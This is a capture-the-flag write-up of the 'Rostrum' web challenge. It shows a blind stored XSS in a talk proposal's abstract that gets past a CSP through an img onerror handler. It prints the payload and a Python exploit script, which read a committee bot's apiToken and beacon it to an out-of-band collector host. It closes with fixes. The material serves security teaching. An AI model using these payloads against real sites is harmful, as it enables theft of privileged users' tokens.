---
title: "Hack The Holidays CTF 2026: Rostrum (Web, Stored XSS)"
description: "A booby-trapped talk proposal, read by the programme committee."
date: 2026-12-28 21:20:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, xss, stored-xss, csp]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Stored XSS (CSP analysis, OOB exfiltration) |
| **Difficulty** | Hard (350 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{ce1b10fad547b33dcb5ba6c479dbf9c6}` |
| **Solved By** | **0xR3v3ng3r** |

---

### Blind stored XSS against a committee, read through the CSP

**Overview.** Rostrum is the call-for-papers desk for conferences: a speaker submits a talk proposal, then the programme committee reads every proposal in one place. That pattern, "content I provide will later be read by a privileged human or bot", is the classic playground for blind stored XSS, with the committee as the victim.

**Reconnaissance.** We find the "Submit a talk" form (`/submit`): title, speaker, email, track, abstract, bio. Proposals are shown in a public preview on `/submissions`, and above all they are reviewed by the committee in a reserved area. The challenge also provides an out-of-band collaborator (Interact / OOB): a small server that logs every request it receives. Its presence is a strong hint that the intended solution exfiltrates data out of band (because the victim, the committee, is not me, so I must capture what its browser sends).

**Studying the CSP.** Before injecting, we read the site's Content-Security-Policy, because it dictates what is executable:

![The CSP and what it allows](/assets/img/posts/hack-the-holidays-2026/rostrum/fig1_csp.png){: .shadow .rounded-10 }

- `script-src 'self'` without `'unsafe-inline'` for tags, so injected `<script>` are blocked;
- but inline event handlers such as `onerror` are allowed (the policy has no `script-src-attr 'none'`);
- no `'unsafe-eval'`, so `eval()` is forbidden;
- `img-src *`, so we can load an image toward any domain, an exfiltration channel via image beacon.

Conclusion: a `<script>` will not pass, but an `<img onerror="...">` with inline code (no `eval`) will, and we exfiltrate via `new Image().src = 'https://oob/...'`.

**The vulnerability: stored XSS through the abstract.** The abstract field is rendered without sanitization in the committee view. We place there:

```html
<img src=x onerror="
  var t=(localStorage.getItem('rostrum.apiToken')||'');
  new Image().src='https://OOB/ls?d=rostrum.apiToken='+encodeURIComponent(t);
  fetch('/api/me').then(r=>r.text()).then(d=>{ new Image().src='https://OOB/me?d='+encodeURIComponent(d); });
">
```

What are we after? Analysing the committee front end, the app stores a `rostrum.apiToken` in the committee's localStorage, and that is the flag. The payload reads it and beacons it to our OOB collaborator.

**Trigger and flag capture.** We submit the proposal. Soon after, the committee bot opens the proposal list, the `onerror` runs in its browser, reads its `localStorage['rostrum.apiToken']` and fires the image request to our OOB. We read the collaborator's HTTP log:

![OOB exfiltration of the apiToken](/assets/img/posts/hack-the-holidays-2026/rostrum/fig2_flag.png){: .shadow .rounded-10 }

```
GET /ls?d=rostrum.apiToken=WEBVERSE%7Bce1b10fad547b33dcb5ba6c479dbf9c6%7D
```

Once URL-decoded (`%7B` to `{`, `%7D` to `}`), we get the flag.

**Flag:** `WEBVERSE{ce1b10fad547b33dcb5ba6c479dbf9c6}`

### Final exploit (A to Z)

`exploit.py` submits a proposal whose abstract carries the `<img onerror=...>` payload that exfiltrates `rostrum.apiToken` to an OOB collaborator passed as an argument.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com https://<my-oob-host>
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Rostrum" (Hack The Holiday's 2026, HARD, 350 pts)
--------------------------------------------------------------------------
Bureau d'appel a communications (call-for-papers). Un speaker soumet une
proposition de talk ; le COMITE de programme (un bot) la relit dans son espace.
La CSP autorise les gestionnaires d'evenements inline (onerror) mais bloque
<script> et 'unsafe-eval'. img-src * -> exfiltration possible par image beacon.
=> XSS stocke en aveugle via l'abstract : <img onerror=...> lit /api/me
(rostrum.apiToken = le flag) + localStorage et l'envoie a un collaborateur
hors-bande (Interact). Le flag arrive dans l'historique HTTP du collaborateur.

Usage : python exploit.py https://<instance>...  https://<oob-host>
"""
import sys, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
OOB  = sys.argv[2].rstrip("/") if len(sys.argv) > 2 else "https://YOUR-OOB-HOST"

# Code inline (pas d'eval : la CSP interdit 'unsafe-eval'). Beacon image vers l'OOB.
JS = (
    "var t=(localStorage.getItem('rostrum.apiToken')||'');"
    "new Image().src='" + OOB + "/ls?d=rostrum.apiToken='+encodeURIComponent(t);"
    "fetch('/api/me').then(r=>r.text()).then(function(d){"
    "new Image().src='" + OOB + "/me?d='+encodeURIComponent(d);});"
)
ABSTRACT = '<img src=x onerror="' + JS + '">'

def main():
    s = requests.Session()
    # Soumission d'une proposition de talk ; l'abstract porte le payload XSS.
    data = {
        "title": "Zero-downtime migrations",
        "speaker": "Alex Researcher",
        "email": "alex@example.com",
        "track": "Platform and Infrastructure",
        "abstract": ABSTRACT,
        "bio": "Speaker",
    }
    r = s.post(BASE + "/submit", data=data, allow_redirects=True, timeout=20)
    print("[*] soumission :", r.status_code, "len", len(r.text))
    print("[*] Le comite (bot) va relire la proposition et declencher le onerror.")
    print("[*] Surveille l'historique HTTP de ton collaborateur OOB :")
    print("    GET " + OOB + "/ls?d=rostrum.apiToken=WEBVERSE{...}   <= le flag")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** We submit a talk proposal whose abstract field contains an `<img onerror=...>` XSS payload. The text is stored and reflected without sanitization in the area where the committee reviews proposals. Because the CSP forbids `<script>` but allows inline handlers, the `onerror` runs in the committee's browser; there it reads the `rostrum.apiToken` secret from localStorage and exfiltrates it via an image beacon (`img-src *`) to our out-of-band collaborator. The flag shows up in that collaborator's HTTP log.

**The logic behind the challenge.** This is stored XSS (CWE-79) with two twists. First, the victim is a privileged account (the committee): the XSS does not steal a plain session but an application secret (`apiToken`) reachable only on the committee side. Second, the challenge forces a careful read of the CSP: a policy that blocks `<script>` gives a false sense of protection, but if it forgets to forbid inline event-handler attributes (`script-src-attr` / `unsafe-hashes`) and leaves `img-src *`, it leaves the `onerror` + beacon path wide open. The OOB collaborator captures the idea that in blind XSS the attacker does not see the page: it must make the victim's browser speak to a channel it controls.

**How to fix it.** The primary fix is content sanitization/escaping: the abstract (and every free-text field) must be HTML-escaped on display, or passed through a sanitizer (DOMPurify) at render, so an `<img onerror>` is neutralized. As defense in depth, harden the CSP: add `script-src-attr 'none'` (or `base-uri 'none'` and no `unsafe-inline`) to block inline event handlers, and restrict `img-src` / `connect-src` to known origins to cut the exfiltration channels. Finally, do not store a secret (`apiToken`) in localStorage, readable by any script on the page: an API token should stay server-side or in an `HttpOnly` cookie, out of JavaScript's reach, which would have made the exfiltration pointless.

---

*Challenge solved by **0xR3v3ng3r***
